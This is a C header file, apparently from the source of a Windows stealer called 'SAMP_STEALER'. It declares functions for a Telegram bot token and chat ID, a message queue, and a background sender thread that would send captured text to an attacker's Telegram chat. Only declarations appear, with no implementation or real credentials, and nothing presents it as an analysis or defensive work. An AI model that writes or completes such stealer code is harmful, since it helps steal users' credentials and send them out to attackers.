#ifndef SAMP_STEALER_TELEGRAM_H
#define SAMP_STEALER_TELEGRAM_H

#include <windows.h>
#include <stddef.h>

void        tg_config_init(HMODULE self, char *dir_out, size_t dir_cap);
const char *tg_bot_token(void);
const char *tg_chat_id(void);

int         tg_queue_init(void);
int         tg_queue_push(const char *text_utf8);
DWORD WINAPI tg_sender_thread(LPVOID param);

#endif
